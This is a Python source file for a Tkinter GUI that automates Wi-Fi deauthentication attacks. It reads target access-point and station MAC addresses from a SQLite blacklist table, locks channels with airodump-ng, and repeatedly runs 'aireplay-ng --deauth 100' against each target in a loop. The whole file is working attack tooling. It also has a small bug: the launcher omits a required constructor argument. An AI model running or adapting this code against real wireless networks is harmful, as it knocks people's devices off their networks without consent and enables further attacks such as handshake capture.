import os
import sys
import subprocess
import threading
from threading import Lock
import time
import sqlite3
import tkinter as tk
from tkinter import ttk, scrolledtext
from airodump_script import get_available_interfaces
from config import db_path, deauth_log_path

database_data = []
interface = None
executed_command = None
command_lock = threading.Lock()
lock_process = None
running = True

def is_BL_mac():
    global database_data
    for attempt in range(3):
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            cursor.execute("SELECT bssid_mac, station_mac, channel FROM BL_MAC_ADDRESS")
            data = cursor.fetchall()
            conn.close()

            if data:
                database_data = data
                with open(deauth_log_path, "a") as log_file:
                    log_file.write(f"\nDatabase updated: {len(data)} targets found: {data}")
            else:
                database_data = []
            return
        except sqlite3.OperationalError as e:
            if attempt < 2:
                time.sleep(3)
            else:
                with open(deauth_log_path, "a") as log_file:
                    log_file.write("\nFailed to read BL_MAC_ADDRESS\n")
                database_data = []

def get_interface():
    global interface
    available_interfaces = get_available_interfaces()
    if available_interfaces:
        interface = available_interfaces[0]
        with open(deauth_log_path, "a") as log_file:
            log_file.write(f"\nUsing interface: {interface}")
    else:
        interface = None

def auto_update():
    while True:
        is_BL_mac()
        get_interface()
        time.sleep(10)

def clean_log():
    if os.path.exists(deauth_log_path):
        with open(deauth_log_path, "r") as f:
            lines = f.readlines()
        if len(lines) > 10000:
            with open(deauth_log_path, "w") as f:
                f.writelines(lines[-10000:])

def lock_channel(bssid, channel, interface):
    global lock_process
    command = ['sudo', 'airodump-ng', '--bssid', bssid, '--channel', str(channel), interface]
    lock_process = subprocess.Popen(command, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def stop_lock_channel():
    global lock_process
    if lock_process:
        lock_process.terminate()
        lock_process = None

def run_aireplay(bssid, target_mac, channel, interface, log_widget, status_bar):
    global executed_command, running
    if not interface or not running:
        return

    threading.Thread(target=lock_channel, args=(bssid, channel, interface), daemon=True).start()
    if target_mac:
        command = ['sudo', 'aireplay-ng', '--deauth', '100', '-a', bssid, '-c', target_mac, interface]
    else:
        command = ['sudo', 'aireplay-ng', '--deauth', '100', '-a', bssid, interface]

    with command_lock:
        if executed_command is None or executed_command != command:
            executed_command = command
            with open(deauth_log_path, "a") as log_file:
                log_file.write(f"\nExecuting Command: {' '.join(command)}")

    try:
        timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
        log_widget.configure(state=tk.NORMAL)
        log_widget.insert(tk.END, f"[{timestamp}] Running: {' '.join(command)}\n")
        log_widget.see(tk.END)
        log_widget.configure(state=tk.DISABLED)

        process = subprocess.Popen(command, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        stdout, stderr = process.communicate()

        executed_command = None
        log_widget.configure(state=tk.NORMAL)
        log_widget.insert(tk.END, f"[{timestamp}] Deauthenticated: {target_mac if target_mac else bssid}\n")
        status_bar.show_message(f"Deauthenticated ==> {target_mac if target_mac else bssid}")
        log_widget.see(tk.END)
        log_widget.configure(state=tk.DISABLED)

    except Exception as e:
        log_widget.configure(state=tk.NORMAL)
        log_widget.insert(tk.END, f"Error occurred: {str(e)}\n")
        log_widget.see(tk.END)
        log_widget.configure(state=tk.DISABLED)

class DeauthLog:
    def __init__(self, root, status_bar):
        self.root = root
        self.status_bar = status_bar
        self.frame = ttk.Frame(root)
        self.frame.pack(fill="both", expand=True)

        self.text_log = scrolledtext.ScrolledText(self.frame, state=tk.DISABLED)
        self.text_log.pack(fill="both", expand=True, padx=10, pady=5)

        button_frame = ttk.Frame(self.frame)
        button_frame.pack(fill="x", pady=5)
        
        self.stop_button = ttk.Button(button_frame, text="Stop", command=self.SW_attack)
        self.stop_button.pack(side="left", padx=5)

        self.clear_log_button = ttk.Button(button_frame, text="Clear Log", command=self.clear_log)
        self.clear_log_button.pack(side="left", padx=5)

        threading.Thread(target=self.run_attack, daemon=True).start()
        threading.Thread(target=auto_update, daemon=True).start()
        threading.Thread(target=clean_log, daemon=True).start()

    def SW_attack(self):
        global running
        timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
        if running:
            running = False
            stop_lock_channel()
            self.text_log.configure(state=tk.NORMAL)
            self.text_log.insert(tk.END, f"[{timestamp}] Stopped To Send Deauth Packets\n")
            self.text_log.see(tk.END)
            self.text_log.configure(state=tk.DISABLED)
            self.stop_button.config(text="Continue")
        else:
            running = True
            self.text_log.configure(state=tk.NORMAL)
            self.text_log.insert(tk.END, f"[{timestamp}] Continued To Send Deauth Packets\n")
            self.text_log.see(tk.END)
            self.text_log.configure(state=tk.DISABLED)
            self.stop_button.config(text="Stop")
            threading.Thread(target=self.run_attack, daemon=True).start()

    def clear_log(self):
        timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
        self.text_log.configure(state=tk.NORMAL)
        self.text_log.delete('1.0', tk.END)
        self.text_log.insert(tk.END, f"[{timestamp}] Log Cleared\n")
        self.text_log.configure(state=tk.DISABLED)

    def run_attack(self):
        global database_data
        while running:
            if not database_data or not interface:
                time.sleep(3)
                continue

            channel_groups = {}
            for bssid, target_mac, channel in database_data:
                if channel not in channel_groups:
                    channel_groups[channel] = []
                channel_groups[channel].append((bssid, target_mac))

            for channel, targets in channel_groups.items():
                if not running:
                    break

                stop_lock_channel()
                threading.Thread(target=lock_channel, args=(targets[0][0], channel, interface), daemon=True).start()
                time.sleep(3)

                for bssid, target_mac in targets:
                    if not running:
                        break
                    threading.Thread(target=run_aireplay, args=(bssid, target_mac, channel, interface, self.text_log, self.status_bar), daemon=True).start()
                    time.sleep(5)            

def run_aireplay_script_threaded():
    root = tk.Tk()
    app = DeauthLog(root)
    root.mainloop()

if __name__ == "__main__":
    if os.geteuid() != 0:
        print("Please run this script using sudo")
    else:
        print("Script is running, please wait...")
        run_aireplay_script_threaded()